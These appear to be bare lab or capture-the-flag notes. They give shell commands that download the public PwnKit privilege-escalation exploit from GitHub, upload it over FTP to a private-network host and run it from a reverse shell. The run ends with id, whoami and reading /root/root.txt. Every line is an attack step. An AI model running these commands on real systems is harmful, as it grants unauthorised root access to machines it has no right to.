
curl -fsSL https://raw.githubusercontent.com/ly4k/PwnKit/main/PwnKit -o PwnKit

chmod +x PwnKit

ls -la PwnKit

ftp 192.168.56.4

put PwnKit
ls
bye

*on reverse shell*

cd /tmp

cp /var/www/html/files/PwnKit .

chmod +x PwnKit

./PwnKit

id

whoami

cat /root/root.txt
